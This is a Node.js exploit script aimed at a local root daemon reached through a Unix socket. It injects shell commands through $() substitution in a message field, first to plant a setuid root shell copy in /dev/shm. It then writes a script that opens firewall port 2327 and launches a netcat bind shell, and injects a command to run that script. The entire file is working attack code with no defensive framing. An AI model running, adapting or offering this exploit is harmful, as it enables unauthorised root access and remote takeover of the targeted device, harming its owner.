'use strict';
const net = require('net');
const fs = require('fs');
const cp = require('child_process');

function one(payload) {
  return new Promise((resolve) => {
    const chunks = [];
    let done = false;
    const finish = (extra) => {
      if (done) return;
      done = true;
      resolve(Object.assign({ payload: payload.slice(0, 70), text: Buffer.concat(chunks).toString('utf8').slice(0, 80) }, extra || {}));
    };
    const c = net.createConnection('/var/run/superwatch_socket', () => {
      const b = Buffer.from(payload, 'utf8');
      const h = Buffer.alloc(4);
      h.writeUInt32LE(b.length, 0);
      c.write(Buffer.concat([h, b]));
    });
    c.setTimeout(15000);
    c.on('data', (d) => chunks.push(d));
    c.on('end', () => finish());
    c.on('timeout', () => { c.destroy(); finish({ timeout: true }); });
    c.on('error', (e) => finish({ err: String(e) }));
  });
}

const SCRIPT = `#!/bin/sh
IPT=/usr/local/bin/iptables
$IPT -C INPUT -p tcp --dport 2327 -j ACCEPT 2>/dev/null || $IPT -I INPUT 1 -p tcp --dport 2327 -j ACCEPT
$IPT -C FIREWALL_IN_EULAON -p tcp --dport 2327 -j ACCEPT 2>/dev/null || $IPT -I FIREWALL_IN_EULAON 1 -p tcp --dport 2327 -j ACCEPT
/bin/toybox_selinux setsid /bin/toybox_selinux netcat -p 2327 -L /bin/sh -i </dev/null >/var/local/nc7.out 2>&1 &
echo "started $(date)" > /var/local/start_root.log
grep -i ':0917' /proc/net/tcp >> /var/local/start_root.log
`;

module.exports = async function () {
  const out = {};
  if (!fs.existsSync('/dev/shm/rs')) {
    out.basic = await one('993:55:993;$(cp /bin/sh /dev/shm/rs&&chmod 4755 /dev/shm/rs);A;');
  }
  try {
    fs.writeFileSync('/var/local/start_root.sh', SCRIPT);
    fs.chmodSync('/var/local/start_root.sh', 0o755);
    out.write = 'ok';
  } catch (e) { out.write = 'ERR ' + e.code; }
  const tcp = cp.execSync("grep -i ':0917' /proc/net/tcp || true", { timeout: 3000 }).toString();
  if (!tcp.trim()) {
    out.inject = await one('994:55:994;$(sh /var/local/start_root.sh);A;');
  } else {
    out.inject = 'already-listening';
  }
  out.tcp = cp.execSync("grep -i ':0917' /proc/net/tcp || echo none", { timeout: 3000 }).toString().slice(0, 200);
  return out;
};
